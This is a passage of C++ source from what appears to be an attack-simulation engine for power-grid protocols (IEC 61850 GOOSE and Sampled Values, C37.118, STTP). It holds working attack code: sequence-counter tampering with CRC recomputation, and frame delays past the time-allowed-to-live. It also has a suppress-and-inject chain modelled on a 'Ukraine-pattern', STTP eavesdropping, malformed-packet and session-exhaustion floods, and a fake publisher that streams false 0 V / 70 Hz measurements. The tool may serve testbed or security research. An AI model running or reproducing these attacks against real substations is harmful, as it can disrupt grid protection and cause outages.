        uint32_t curSOC = ((uint32_t)f[6]<<24)|((uint32_t)f[7]<<16)|((uint32_t)f[8]<<8)|f[9];
        uint32_t newSOC;
        switch (m_params.stNumMode) {
            case 1: newSOC = curSOC - 1; break;
            case 2: newSOC = curSOC + 1000; break;
            case 3: newSOC = 0; break;
            default: newSOC = curSOC + (uint32_t)(fastRand() % 65536 + 1); break;
        }
        f[6]=(newSOC>>24)&0xFF; f[7]=(newSOC>>16)&0xFF;
        f[8]=(newSOC>> 8)&0xFF; f[9]= newSOC     &0xFF;

        // FRACSEC counter (sqNum equivalent): V2=[10-13], V3 FRACSEC=[11-13]
        size_t fracOff = isC37v3(d) ? 11 : 10;
        if (fracOff + 3 <= n - 2) {
            uint32_t curFRAC = ((uint32_t)f[fracOff]<<16)|((uint32_t)f[fracOff+1]<<8)|f[fracOff+2];
            uint32_t newFRAC;
            switch (m_params.sqNumMode) {
                case 1: newFRAC = 0; break;
                case 2: newFRAC = curFRAC; break;
                case 3: newFRAC = (curFRAC + 10) & 0xFFFFFF; break;
                default: newFRAC = fastRand() & 0xFFFFFF; break;
            }
            f[fracOff]   = (newFRAC>>16) & 0xFF;
            f[fracOff+1] = (newFRAC>> 8) & 0xFF;
            f[fracOff+2] =  newFRAC      & 0xFF;
        }

        uint16_t crc = crc16_ccitt(f, n - 2);
        f[n-2] = (crc>>8)&0xFF; f[n-1] = crc&0xFF;
        ++m_modified;
        return frame;
    }

    const uint8_t *apdu = d + h.apduOff;
    size_t apduLen = n - h.apduOff;

    if (h.ethertype == 0x88B8) {
        // Read current stNum / sqNum from frame to allow relative modes
        size_t inner = 1; ber_decode_length(apdu, inner);
        size_t vLen = 0;
        uint32_t curSt = 0, curSq = 0;
        int stOff = findTlv(apdu, apduLen, inner, 0x85, vLen);
        if (stOff >= 0 && vLen <= 4) curSt = readBE(apdu + stOff, vLen);
        int sqOff2 = findTlv(apdu, apduLen, inner, 0x86, vLen);
        if (sqOff2 >= 0 && vLen <= 4) curSq = readBE(apdu + sqOff2, vLen);

        // stNumMode: 0=Random, 1=Rollback(cur-1), 2=Jump+1000, 3=Zero
        uint32_t newSt;
        switch (m_params.stNumMode) {
            case 1:  newSt = (curSt > 0) ? curSt - 1 : 65534; break;
            case 2:  newSt = curSt + 1000; break;
            case 3:  newSt = 0; break;
            default: newSt = fastRand() % 65535 + 1; break;
        }

        // sqNumMode: 0=Random, 1=ResetZero, 2=Freeze(same), 3=FastIncrement(+10)
        uint32_t newSq;
        switch (m_params.sqNumMode) {
            case 1:  newSq = 0; break;
            case 2:  newSq = curSq; break;
            case 3:  newSq = curSq + 10; break;
            default: newSq = fastRand() % 65535; break;
        }

        auto newApdu = mutateGooseApdu(apdu, apduLen,
            false, 0, false, 0, 0xFF,
            true, newSt, true, newSq);
        ++m_modified;
        return rebuildFrame(d, n, h, newApdu);
    } else {
        // SV: corrupt smpCnt (tag 0x82 inside first ASDU)
        std::vector<uint8_t> out(apdu, apdu + apduLen);
        if (apduLen >= 2 && apdu[0] == 0x60) {
            size_t idx = 1;
            ber_decode_length(apdu, idx);
            size_t vLen2 = 0;
            int aseqOff = findTlv(apdu, apduLen, idx, 0xA2, vLen2);
            if (aseqOff >= 0) {
                int asduOff = findTlv(apdu, apduLen, (size_t)aseqOff, 0x30, vLen2);
                if (asduOff >= 0) {
                    int scOff = findTlv(apdu, apduLen, (size_t)asduOff, 0x82, vLen2);
                    if (scOff >= 0 && vLen2 <= 4) {
                        uint32_t curSc = readBE(apdu + scOff, vLen2);
                        uint32_t newSc;
                        // Use sqNumMode for smpCnt; stNumMode unused for SV
                        switch (m_params.sqNumMode) {
                            case 1:  newSc = 0; break;
                            case 2:  newSc = curSc; break;
                            case 3:  newSc = curSc + 10; break;
                            default: newSc = fastRand() % 4000; break;
                        }
                        writeBE(out.data() + scOff, newSc, vLen2);
                    }
                }
            }
        }
        ++m_modified;
        return rebuildFrame(d, n, h, out);
    }
}

// 14 – Delay Attack: queue frame with timed release
std::vector<uint8_t> AttackEngine::processDelayAtk(const uint8_t *d, size_t n,
                                                     const FrameHdr &h) {
    // Compute how long to hold this frame
    int holdMs = m_params.delayMs;

    switch (m_params.delayMode) {
    case 1: { // Variable: random in [delayMinMs, delayMaxMs]
        int range = std::max(1, m_params.delayMaxMs - m_params.delayMinMs);
        holdMs = m_params.delayMinMs + (int)(fastRand() % range);
        break;
    }
    case 2: { // TAL-Expiry: extract real TAL from frame, fall back to configured value
        int realTal = m_params.talValueMs;  // default fallback
        if (h.ethertype == 0x88B8 && n > h.apduOff + 2) {
            const uint8_t *apdu = d + h.apduOff;
            size_t apduLen = n - h.apduOff;
            if (apdu[0] == 0x61) {
                size_t inner = 1; ber_decode_length(apdu, inner);
                size_t vLen = 0;
                int talOff = findTlv(apdu, apduLen, inner, 0x81, vLen);
                if (talOff >= 0 && vLen >= 1 && vLen <= 4) {
                    uint32_t t = 0;
                    for (size_t i = 0; i < vLen; ++i) t = (t << 8) | apdu[talOff + i];
                    realTal = (int)t;
                }
            }
        }
        holdMs = realTal + m_params.delayTalMarginMs;
        ++m_talHits;   // TAL-Expiry mode: every queued frame exceeds subscriber TAL by design
        break;
    }
    case 3: { // Selective: only delay state-change frames (sqNum == 0 in GOOSE)
        if (h.ethertype == 0x88B8) {
            int stNum = 0, sqNum = 0;
            extractGooseSeq(d + h.apduOff, n - h.apduOff, stNum, sqNum);
            if (sqNum != 0) {
                // Periodic retransmission — forward immediately without delay
                return std::vector<uint8_t>(d, d + n);
            }
        }
        // State-change (sqNum=0) or SV: apply configured delay
        break;
    }
    default: break; // Fixed
    }

    // Push into timed queue; drop oldest if queue full
    int64_t releaseUs = hires_timestamp_us() + (int64_t)holdMs * 1000;
    {
        std::lock_guard<std::mutex> lk(m_delayMtx);
        if ((int)m_delayQueue.size() >= m_params.delayQueueDepth) {
            ++m_dropped;            // overflow — discard
        } else {
            m_delayQueue.push_back({releaseUs, std::vector<uint8_t>(d, d + n)});
        }
    }
    return {};  // suppress immediate forwarding
}

// 14 – Delay Attack: background thread that releases frames on schedule
// Uses precisionSleepUs() (busy-wait < 10 ms) for TAL-Expiry accuracy (Phase 4.4)
void AttackEngine::runDelayQueue() {
    int64_t lastHwmWarnUs = 0;  // throttle HWM warning to once per second
    while (m_running) {
        // Peek at next release time; use precision sleep if < 10 ms, else 1 ms coarse poll
        int64_t sleepUs = 1000;  // default: 1 ms poll interval
        {
            std::lock_guard<std::mutex> lk(m_delayMtx);
            if (!m_delayQueue.empty()) {
                int64_t nextRelease = m_delayQueue.front().first;
                int64_t remaining   = nextRelease - hires_timestamp_us();
                if (remaining > 0 && remaining < 10000)
                    sleepUs = remaining;  // precision sub-10ms window: busy-wait below
                else if (remaining <= 0)
                    sleepUs = 0;
            }
        }
        if (sleepUs > 0)
            precisionSleepUs(sleepUs);

        int64_t now = hires_timestamp_us();
        // High-water mark warning: alert at 80% queue depth, throttled to 1×/second
        {
            std::lock_guard<std::mutex> lk(m_delayMtx);
            int hwm = (int)(m_params.delayQueueDepth * 0.8);
            if ((int)m_delayQueue.size() >= hwm && m_params.delayQueueDepth > 0
                && now - lastHwmWarnUs >= 1000000) {
                lastHwmWarnUs = now;
                emit logMessage("WARN", QString("Delay queue at %1/%2 — consider reducing capture rate.")
                    .arg((int)m_delayQueue.size()).arg(m_params.delayQueueDepth));
            }
            while (!m_delayQueue.empty() && m_delayQueue.front().first <= now) {
                auto &frame = m_delayQueue.front().second;
                inject(frame.data(), frame.size());
                m_delayQueue.pop_front();
            }
        }
    }
}

// ── Phase 4.2 – Attack Chain: Suppress-and-Inject ────────────────────────
// Sequences through m_params.chainStages[], running each stage for durationMs,
// then switching to the next. The capture dispatch in onFrame() observes
// m_params.scenario which we update atomically between stages.
//
// Default Ukraine-pattern: Suppression(500ms) → FalseInjection(200ms) → Suppression(forever)
void AttackEngine::runAttackChain() {
    if (m_params.chainStageCount <= 0) {
        // Default chain: suppress 500ms → inject 200ms → suppress 2000ms → repeat
        AttackChainStage defChain[3];
        defChain[0].scenario  = Scenario::MsgSuppression;  defChain[0].durationMs = 500;
        defChain[1].scenario  = Scenario::FalseInjection;  defChain[1].durationMs = 200;
        defChain[2].scenario  = Scenario::MsgSuppression;  defChain[2].durationMs = 2000;
        int count = 3;

        emit logMessage("INFO", "AttackChain: running default Ukraine-pattern "
                        "(Suppress 500ms → FalseInject 200ms → Suppress 2000ms)");
        while (m_running) {
            for (int i = 0; i < count && m_running; ++i) {
                m_params.scenario = defChain[i].scenario;
                emit logMessage("INFO", QString("AttackChain: stage %1 — %2 (%3 ms)")
                    .arg(i+1).arg(scenarioName(defChain[i].scenario))
                    .arg(defChain[i].durationMs));
                // For FalseInjection stage: spawn injection sub-thread
                std::thread injectThread;
                if (defChain[i].scenario == Scenario::FalseInjection)
                    injectThread = std::thread([this]{ runFalseInjector(); });
                std::this_thread::sleep_for(std::chrono::milliseconds(defChain[i].durationMs));
                if (defChain[i].scenario == Scenario::FalseInjection) {
                    bool wasRunning = m_running.load();
                    m_running = false;
                    if (injectThread.joinable()) injectThread.join();
                    m_running = wasRunning;
                }
            }
        }
        return;
    }

    // User-configured chain
    while (m_running) {
        for (int i = 0; i < m_params.chainStageCount && m_running; ++i) {
            auto &stage = m_params.chainStages[i];
            m_params.scenario = stage.scenario;
            emit logMessage("INFO", QString("AttackChain: stage %1/%2 — %3 (%4 ms)")
                .arg(i+1).arg(m_params.chainStageCount)
                .arg(scenarioName(stage.scenario)).arg(stage.durationMs));
            std::thread injectThread;
            bool needsInjectThread =
                (stage.scenario == Scenario::FalseInjection ||
                 stage.scenario == Scenario::DenialOfService  ||
                 stage.scenario == Scenario::PacketFlooding);
            if (needsInjectThread) {
                switch (stage.scenario) {
                    case Scenario::FalseInjection: injectThread = std::thread([this]{ runFalseInjector(); }); break;
                    case Scenario::DenialOfService: injectThread = std::thread([this]{ runDoSFlood(); }); break;
                    case Scenario::PacketFlooding:  injectThread = std::thread([this]{ runPacketFlood(); }); break;
                    default: break;
                }
            }
            std::this_thread::sleep_for(std::chrono::milliseconds(stage.durationMs));
            if (needsInjectThread && injectThread.joinable()) {
                bool wasRunning = m_running.load();
                m_running = false;
                injectThread.join();
                m_running = wasRunning;
            }
        }
    }
}

// ── STTP (IEEE 2664-2024) wire-format helpers ─────────────────────────────
// Raw Winsock TCP, no Qt dependency.
namespace sttp_atk {

// GPA opcodes / response codes (mirrors sttp_engine.h)
constexpr uint8_t CMD_META_REFRESH      = 0x01;
constexpr uint8_t CMD_SUBSCRIBE         = 0x02;
constexpr uint8_t CMD_OP_MODES          = 0x06;
constexpr uint8_t CMD_CONFIRM_SIG_CACHE = 0x0A;
constexpr uint8_t RESP_SUCCEEDED        = 0x80;
constexpr uint8_t RESP_DATA             = 0x82;
constexpr uint8_t RESP_SIG_CACHE        = 0x83;
constexpr uint8_t RESP_BASE_TIMES       = 0x84;
constexpr uint8_t DPF_COMPACT           = 0x02;
constexpr int     SIG_COUNT             = 14;

inline uint32_t rd32(const uint8_t *b) {
    return ((uint32_t)b[0]<<24)|((uint32_t)b[1]<<16)|((uint32_t)b[2]<<8)|b[3];
}
inline void wr32(uint8_t *b, uint32_t v) {
    b[0]=(v>>24)&0xFF; b[1]=(v>>16)&0xFF; b[2]=(v>>8)&0xFF; b[3]=v&0xFF;
}

// GPA command frame: [4B pktSize BE][1B opcode][4B payLen BE][payload]
std::vector<uint8_t> make_cmd(uint8_t op, const uint8_t *pay=nullptr, size_t payLen=0) {
    uint32_t pkt = (uint32_t)(payLen + 5);
    std::vector<uint8_t> fr(9 + payLen);
    wr32(fr.data(), pkt); fr[4] = op; wr32(fr.data()+5, (uint32_t)payLen);
    if (pay && payLen) memcpy(fr.data()+9, pay, payLen);
    return fr;
}

// GPA response frame: [4B pktSize BE][1B resp][1B cmd][4B payLen BE][payload]
std::vector<uint8_t> make_resp(uint8_t resp, uint8_t cmd, const uint8_t *pay=nullptr, size_t payLen=0) {
    uint32_t pkt = (uint32_t)(payLen + 6);
    std::vector<uint8_t> fr(10 + payLen);
    wr32(fr.data(), pkt); fr[4]=resp; fr[5]=cmd; wr32(fr.data()+6, (uint32_t)payLen);
    if (pay && payLen) memcpy(fr.data()+10, pay, payLen);
    return fr;
}

// Compact measurement payload: [0x02][4B count=14 BE][14×(1B flags+4B idx BE+4B float BE+2B msOff=0)]
std::vector<uint8_t> make_compact(const float vals[14]) {
    std::vector<uint8_t> pl; pl.reserve(5 + SIG_COUNT*11);
    pl.push_back(DPF_COMPACT);
    pl.push_back(0x00); pl.push_back(0x00); pl.push_back(0x00); pl.push_back((uint8_t)SIG_COUNT);
    for (int i = 0; i < SIG_COUNT; i++) {
        pl.push_back(0x00);                              // flags
        pl.push_back(0); pl.push_back(0); pl.push_back(0); pl.push_back((uint8_t)i); // idx BE
        uint32_t fraw; memcpy(&fraw, &vals[i], 4);
        pl.push_back((fraw>>24)&0xFF); pl.push_back((fraw>>16)&0xFF);
        pl.push_back((fraw>> 8)&0xFF); pl.push_back( fraw    &0xFF);
        pl.push_back(0x00); pl.push_back(0x00);          // msOffset=0
    }
    return pl;
}

// Parse compact payload into vals[14]. Returns false if format mismatch.
bool parse_compact(const uint8_t *pl, size_t plLen, float vals[14]) {
    if (plLen < 5 || pl[0] != DPF_COMPACT) return false;
    size_t off = 5;
    while (off + 11 <= plLen) {
        off += 1; // flags
        uint32_t idx = rd32(pl+off); off += 4;
        uint32_t fraw = rd32(pl+off); off += 4;
        off += 2; // msOffset
        if (idx < 14) memcpy(&vals[idx], &fraw, 4);
    }
    return true;
}

// Rewrite compact payload with new vals (same structure, replace float fields)
std::vector<uint8_t> rewrite_compact(const uint8_t *pl, size_t plLen, const float vals[14]) {
    if (plLen < 5 || pl[0] != DPF_COMPACT) return std::vector<uint8_t>(pl, pl+plLen);
    std::vector<uint8_t> out(pl, pl+plLen);
    size_t off = 5;
    while (off + 11 <= plLen) {
        off += 1; // flags
        uint32_t idx = rd32(out.data()+off); off += 4;
        if (idx < 14) {
            uint32_t fraw; memcpy(&fraw, &vals[idx], 4);
            out[off+0]=(fraw>>24)&0xFF; out[off+1]=(fraw>>16)&0xFF;
            out[off+2]=(fraw>> 8)&0xFF; out[off+3]= fraw    &0xFF;
        }
        off += 4 + 2; // float + msOffset
    }
    return out;
}

// Blocking send-all; returns false on socket error
bool tcp_send(SOCKET s, const uint8_t *data, size_t len) {
    while (len > 0) {
        int n = ::send(s, (const char*)data, (int)len, 0);
        if (n <= 0) return false;
        data += n; len -= (size_t)n;
    }
    return true;
}

// Recv with select timeout (ms). Returns bytes, 0=timeout, -1=closed/error
int tcp_recv_timed(SOCKET s, uint8_t *buf, int bufLen, int timeoutMs=100) {
    fd_set fds; FD_ZERO(&fds); FD_SET(s, &fds);
    struct timeval tv{0, timeoutMs*1000};
    if (::select(0, &fds, nullptr, nullptr, &tv) <= 0) return 0;
    int n = ::recv(s, (char*)buf, bufLen, 0);
    return (n <= 0) ? -1 : n;
}

// Connect TCP; returns INVALID_SOCKET on failure
SOCKET tcp_connect(const std::string &ip, uint16_t port) {
    SOCKET s = ::socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (s == INVALID_SOCKET) return INVALID_SOCKET;
    sockaddr_in addr{}; addr.sin_family=AF_INET; addr.sin_port=htons(port);
    inet_pton(AF_INET, ip.c_str(), &addr.sin_addr);
    if (::connect(s, (sockaddr*)&addr, sizeof(addr)) != 0) { ::closesocket(s); return INVALID_SOCKET; }
    return s;
}

// Parse one GPA response frame from buf[off…]. Advances off past frame.
// Returns false on incomplete (off unchanged) or malformed (off+1).
bool parse_resp_frame(const std::vector<uint8_t> &buf, size_t &off,
                      uint8_t &resp, uint8_t &cmd, size_t &payOff, size_t &payLen) {
    if (buf.size() - off < 10) return false;
    uint32_t pktSize = rd32(buf.data()+off);
    if (pktSize < 6u || pktSize > 10u*1024u*1024u) { ++off; return false; }
    if (buf.size() - off < (size_t)(4u+pktSize)) return false;
    resp = buf[off+4]; cmd = buf[off+5];
    uint32_t payLenU = rd32(buf.data()+off+6);
    if (payLenU + 6u != pktSize) { ++off; return false; }
    payOff = off+10; payLen = payLenU; off += 4u+pktSize;
    return true;
}

// Parse one GPA command frame: [4B pktSize][1B opcode][4B payLen][payload]
bool parse_cmd_frame(const std::vector<uint8_t> &buf, size_t &off,
                     uint8_t &opcode, size_t &payOff, size_t &payLen) {
    if (buf.size() - off < 9) return false;
    uint32_t pktSize = rd32(buf.data()+off);
    if (pktSize < 5u || pktSize > 10u*1024u*1024u) { ++off; return false; }
    if (buf.size() - off < (size_t)(4u+pktSize)) return false;
    opcode = buf[off+4];
    uint32_t payLenU = rd32(buf.data()+off+5);
    if (payLenU + 5u != pktSize) { ++off; return false; }
    payOff = off+9; payLen = payLenU; off += 4u+pktSize;
    return true;
}

// Send subscriber handshake: OP_MODES (compact, no TSSC) + META_REFRESH + SUBSCRIBE
bool send_sub_handshake(SOCKET s) {
    constexpr uint32_t opModes = 0x06000042u; // version=2, compact mode
    uint8_t modesPl[4] = {(opModes>>24)&0xFF,(opModes>>16)&0xFF,(opModes>>8)&0xFF,opModes&0xFF};
    auto c1 = make_cmd(CMD_OP_MODES, modesPl, 4);
    auto c2 = make_cmd(CMD_META_REFRESH);
    uint8_t star = '*';
    auto c3 = make_cmd(CMD_SUBSCRIBE, &star, 1);
    return tcp_send(s, c1.data(), c1.size()) &&
           tcp_send(s, c2.data(), c2.size()) &&
           tcp_send(s, c3.data(), c3.size());
}

} // namespace sttp_atk

// ─── STTP Eavesdrop ────────────────────────────────────────────────────────
// Connect as a subscriber, decode compact measurement packets, emit log entries.
void AttackEngine::runSttpEavesdrop() {
    std::string sttpIP = "127.0.0.1";
    uint16_t    sttpPort = m_cfg.sttpPort ? (uint16_t)m_cfg.sttpPort : 9890;
    for (auto &cb : m_cfg.cbs) if (!cb.multicastIP.empty()) { sttpIP = cb.multicastIP; break; }

    emit logMessage("INFO", QString("[STTP Eavesdrop] Connecting to %1:%2")
                    .arg(QString::fromStdString(sttpIP)).arg(sttpPort));

    SOCKET s = sttp_atk::tcp_connect(sttpIP, sttpPort);
    if (s == INVALID_SOCKET) {
        emit errorOccurred(QString("STTP Eavesdrop: cannot connect to %1:%2")
                           .arg(QString::fromStdString(sttpIP)).arg(sttpPort));
        return;
    }
    if (!sttp_atk::send_sub_handshake(s)) {
        emit errorOccurred("STTP Eavesdrop: handshake failed");
        ::closesocket(s); return;
    }

    std::vector<uint8_t> buf; buf.reserve(4096);
    uint8_t tmp[4096];
    uint32_t rxCount = 0;
    bool sigCacheAcked = false;

    while (m_running) {
        int n = sttp_atk::tcp_recv_timed(s, tmp, sizeof(tmp));
        if (n < 0) { emit logMessage("WARN","[STTP Eavesdrop] Connection closed."); break; }
        if (n == 0) continue;
        buf.insert(buf.end(), tmp, tmp+n);

        size_t off = 0;
        while (off < buf.size()) {
            size_t prevOff = off;
            uint8_t resp, cmd; size_t payOff, payLen;
            if (!sttp_atk::parse_resp_frame(buf, off, resp, cmd, payOff, payLen)) {
                if (off == prevOff) break; // incomplete
                continue;
            }
            if (resp == sttp_atk::RESP_SIG_CACHE && !sigCacheAcked) {
                sigCacheAcked = true;
                auto ack = sttp_atk::make_cmd(sttp_atk::CMD_CONFIRM_SIG_CACHE);
                sttp_atk::tcp_send(s, ack.data(), ack.size());
            } else if (resp == sttp_atk::RESP_DATA && payLen >= 5) {
                const uint8_t *pl = buf.data() + payOff;
                if (pl[0] == sttp_atk::DPF_COMPACT) {
                    float vals[14] = {};
                    sttp_atk::parse_compact(pl, payLen, vals);
                    ++m_captured; ++rxCount;
                    if (rxCount % 25 == 1) {
                        emit frameCaptured(
                            QByteArray((const char*)pl, (int)payLen),
                            "STTP", 0, (int)vals[0], (int)(vals[12]*1000), "EAVESDROP");
                        emit logMessage("INFO",
                            QString("[STTP Eavesdrop] #%1 Va=%2V f=%3Hz ROCOF=%4Hz/s")
                            .arg(rxCount)
                            .arg(QString::number(vals[0],'f',0))
                            .arg(QString::number(vals[12],'f',3))
                            .arg(QString::number(vals[13],'f',4)));
                    }
                }
            }
        }
        if (off > 0) buf.erase(buf.begin(), buf.begin()+(ptrdiff_t)off);
    }
    ::closesocket(s);
    emit logMessage("INFO", QString("[STTP Eavesdrop] Done — %1 frames captured").arg(rxCount));
}

// ─── STTP DoS ──────────────────────────────────────────────────────────────
// Mode 0: malformed packet flood.  Mode 1/SessionHandshake: connection exhaustion.
void AttackEngine::runSttpDoS() {
    std::string sttpIP = "127.0.0.1";
    uint16_t    sttpPort = m_cfg.sttpPort ? (uint16_t)m_cfg.sttpPort : 9890;
    for (auto &cb : m_cfg.cbs) if (!cb.multicastIP.empty()) { sttpIP = cb.multicastIP; break; }

    const int mode = m_params.dosMode;
    int effectiveRate = std::max(1, m_params.floodRatePps * m_params.intensityPct / 100);
    int sleepUs = (effectiveRate > 0) ? (1000000 / effectiveRate) : 100;

    emit logMessage("INFO", QString("[STTP DoS] mode=%1 target=%2:%3 rate=%4/s")
        .arg(mode).arg(QString::fromStdString(sttpIP)).arg(sttpPort).arg(effectiveRate));

    bool sessionMode = (mode == 1 || m_params.scenario == Scenario::SessionHandshake);

    if (sessionMode) {
        // Session exhaustion: open many half-open connections; send OP_MODES, never SUBSCRIBE
        std::vector<SOCKET> socks; socks.reserve(80);
        int total = 0;
        while (m_running) {
            SOCKET s = sttp_atk::tcp_connect(sttpIP, sttpPort);
            if (s != INVALID_SOCKET) {
                constexpr uint32_t opModes = 0x06000042u;
                uint8_t pl[4] = {(opModes>>24)&0xFF,(opModes>>16)&0xFF,(opModes>>8)&0xFF,opModes&0xFF};
                auto cmd = sttp_atk::make_cmd(sttp_atk::CMD_OP_MODES, pl, 4);
                sttp_atk::tcp_send(s, cmd.data(), cmd.size());
                socks.push_back(s);
                ++m_injected; ++total;
                if (total % 10 == 1)
                    emit frameCaptured(QByteArray(), "STTP-DoS", 0, total, 0, "CONN");
            }
            if (socks.size() >= 60) {
                for (SOCKET sk : socks) ::closesocket(sk);
                socks.clear();
                emit logMessage("INFO", QString("[STTP DoS] Session flood: %1 connections total").arg(total));
            }
            if (sleepUs > 100)
                std::this_thread::sleep_for(std::chrono::microseconds(sleepUs));
        }
        for (SOCKET sk : socks) ::closesocket(sk);
    } else {
        // Malformed packet flood — connect once, send garbage at high rate
        static const uint8_t bad0[] = {0x00,0x00,0x00,0x04,0xFF,0x00,0x00,0x00,0x00}; // wrong pktSize
        static const uint8_t bad2[] = {0x00,0xFF,0x00,0x00,0x02,0x00,0xFF,0x00,0x00}; // huge payLen
        const uint8_t *bad = (mode == 2) ? bad2 : bad0;
        size_t badLen = (mode == 2) ? sizeof(bad2) : sizeof(bad0);

        SOCKET s = sttp_atk::tcp_connect(sttpIP, sttpPort);
        if (s == INVALID_SOCKET) {
            emit errorOccurred(QString("STTP DoS: cannot connect to %1:%2")
                               .arg(QString::fromStdString(sttpIP)).arg(sttpPort));
            return;
        }
        while (m_running) {
            if (!sttp_atk::tcp_send(s, bad, badLen)) {
                ::closesocket(s);
                s = sttp_atk::tcp_connect(sttpIP, sttpPort);
                if (s == INVALID_SOCKET) { emit logMessage("WARN","[STTP DoS] Server closed — stopping."); break; }
            }
            ++m_injected;
            if (m_injected % 200 == 0)
                emit frameCaptured(QByteArray((const char*)bad,(int)badLen),"STTP-DoS",0,(int)m_injected,0,"INJ");
            if (sleepUs > 100)
                std::this_thread::sleep_for(std::chrono::microseconds(sleepUs));
        }
        ::closesocket(s);
    }
    emit logMessage("INFO", QString("[STTP DoS] Done — %1 injected/connected").arg((int)m_injected));
}

// ─── STTP False Injector ───────────────────────────────────────────────────
// Act as a fake STTP publisher: listen, complete GPA handshake, stream crafted data.
void AttackEngine::runSttpFalseInjector() {
    uint16_t port = m_cfg.sttpPort ? (uint16_t)m_cfg.sttpPort : 9890;
    int effectiveRate = std::max(1, m_params.floodRatePps * m_params.intensityPct / 100);
    int sleepUs = (effectiveRate > 0) ? (1000000 / effectiveRate) : 20000;

    emit logMessage("INFO", QString("[STTP FalseInject] Listening on port %1").arg(port));

    SOCKET listenSock = ::socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
    if (listenSock == INVALID_SOCKET) { emit errorOccurred("STTP FalseInject: socket() failed"); return; }
    int reuse = 1; ::setsockopt(listenSock, SOL_SOCKET, SO_REUSEADDR, (char*)&reuse, sizeof(reuse));
    sockaddr_in addr{}; addr.sin_family=AF_INET; addr.sin_port=htons(port); addr.sin_addr.s_addr=INADDR_ANY;
    if (::bind(listenSock,(sockaddr*)&addr,sizeof(addr)) != 0 || ::listen(listenSock,5) != 0) {
        emit errorOccurred(QString("STTP FalseInject: cannot bind port %1").arg(port));
        ::closesocket(listenSock); return;
    }

    // Minimal signal cache: [4B count=14][14×{4B idx, 16B UUID=0, 4B srcLen=0, 8B ptId=0}]
    std::vector<uint8_t> sigCache;
    sigCache.reserve(4 + 14*32);
    sigCache.push_back(0); sigCache.push_back(0); sigCache.push_back(0); sigCache.push_back(14);
    for (int i = 0; i < 14; i++) {
        sigCache.push_back(0); sigCache.push_back(0); sigCache.push_back(0); sigCache.push_back((uint8_t)i);
        for (int j = 0; j < 16; j++) sigCache.push_back(0); // UUID zeros
        sigCache.push_back(0); sigCache.push_back(0); sigCache.push_back(0); sigCache.push_back(0); // srcLen=0
        for (int j = 0; j < 8; j++) sigCache.push_back(0); // ptId zeros
    }

    float baseVa = 100000.0f, baseFreq = 50.0f;
    int lastVal2 = 0;
    auto nextVals = [&](float vals[14]) {
        float va, freq;
        switch (m_params.injectValue) {
        case 0: va=baseVa; freq=baseFreq; break;                           // nominal
        case 1: va=0.0f;   freq=70.0f;   break;                           // alarming
        case 2: lastVal2^=1; va=lastVal2?0.0f:baseVa; freq=lastVal2?70.0f:baseFreq; break;
        default: va=baseVa; freq=baseFreq; break;
        }
        vals[0]=va;  vals[1]=0.0f;    vals[2]=va;  vals[3]=-120.0f;
        vals[4]=va;  vals[5]=120.0f;  vals[6]=1000.0f; vals[7]=0.0f;
        vals[8]=1000.0f; vals[9]=-120.0f; vals[10]=1000.0f; vals[11]=120.0f;
        vals[12]=freq; vals[13]=0.0f;
    };

    uint32_t clientNum = 0;
    while (m_running) {
        fd_set fds; FD_ZERO(&fds); FD_SET(listenSock, &fds);
        struct timeval tv{0, 200000};
        if (::select(0, &fds, nullptr, nullptr, &tv) <= 0) continue;

        SOCKET client = ::accept(listenSock, nullptr, nullptr);
        if (client == INVALID_SOCKET) continue;
        ++clientNum;
        emit logMessage("INFO", QString("[STTP FalseInject] Client #%1 connected").arg(clientNum));

        std::vector<uint8_t> recvBuf;
        bool opDone = false, subDone = false;

        // Process incoming commands from subscriber; send appropriate responses
        auto drainCmds = [&]() -> bool {
            uint8_t tmp2[2048]; int n = sttp_atk::tcp_recv_timed(client, tmp2, sizeof(tmp2), 30);
            if (n < 0) return false;
            if (n > 0) recvBuf.insert(recvBuf.end(), tmp2, tmp2+n);
            size_t off2 = 0;
            while (off2 < recvBuf.size()) {
                size_t prev2 = off2;
                uint8_t opcode; size_t pOff, pLen;
                if (!sttp_atk::parse_cmd_frame(recvBuf, off2, opcode, pOff, pLen)) {
                    if (off2 == prev2) break; continue;
                }
                if (opcode == sttp_atk::CMD_OP_MODES) {
                    const char *msg = "STTP v2 session established";
                    auto r = sttp_atk::make_resp(sttp_atk::RESP_SUCCEEDED, sttp_atk::CMD_OP_MODES,
                                                  (const uint8_t*)msg, strlen(msg));
                    sttp_atk::tcp_send(client, r.data(), r.size()); opDone = true;
                } else if (opcode == sttp_atk::CMD_META_REFRESH) {
                    const char *meta = "<DataSet><SchemaVersion><VersionNumber>1</VersionNumber></SchemaVersion></DataSet>";
                    auto r = sttp_atk::make_resp(sttp_atk::RESP_SUCCEEDED, sttp_atk::CMD_META_REFRESH,
                                                  (const uint8_t*)meta, strlen(meta));
                    sttp_atk::tcp_send(client, r.data(), r.size());
                } else if (opcode == sttp_atk::CMD_SUBSCRIBE && opDone) {
                    const char *sub = "Subscription established";
                    auto r1 = sttp_atk::make_resp(sttp_atk::RESP_SUCCEEDED, sttp_atk::CMD_SUBSCRIBE,
                                                   (const uint8_t*)sub, strlen(sub));
                    sttp_atk::tcp_send(client, r1.data(), r1.size());
                    auto r2 = sttp_atk::make_resp(sttp_atk::RESP_SIG_CACHE, sttp_atk::CMD_SUBSCRIBE,
                                                   sigCache.data(), sigCache.size());
                    sttp_atk::tcp_send(client, r2.data(), r2.size());
                    // Base times: two int64 Windows FILETIME values (big-endian)
                    FILETIME ft; GetSystemTimeAsFileTime(&ft);
                    uint64_t t0 = ((uint64_t)ft.dwHighDateTime<<32)|ft.dwLowDateTime;
                    uint8_t btPl[16];
                    for (int j=7;j>=0;j--) { btPl[j]=(uint8_t)(t0&0xFF); t0>>=8; }
                    GetSystemTimeAsFileTime(&ft); t0 = ((uint64_t)ft.dwHighDateTime<<32)|ft.dwLowDateTime;
                    for (int j=15;j>=8;j--) { btPl[j]=(uint8_t)(t0&0xFF); t0>>=8; }
                    auto r3 = sttp_atk::make_resp(sttp_atk::RESP_BASE_TIMES, sttp_atk::CMD_SUBSCRIBE, btPl, 16);
                    sttp_atk::tcp_send(client, r3.data(), r3.size());
                    subDone = true;
                }
                // CMD_CONFIRM_SIG_CACHE: no reply needed
            }
            if (off2 > 0) recvBuf.erase(recvBuf.begin(), recvBuf.begin()+(ptrdiff_t)off2);
            return true;
        };

        // Wait for subscribe (up to 5 seconds)
        auto waitStart = std::chrono::steady_clock::now();
        while (m_running && !subDone) {
            if (!drainCmds()) break;
            if (std::chrono::steady_clock::now() - waitStart > std::chrono::seconds(5)) break;
        }

        // Stream data until subscriber disconnects or engine stops
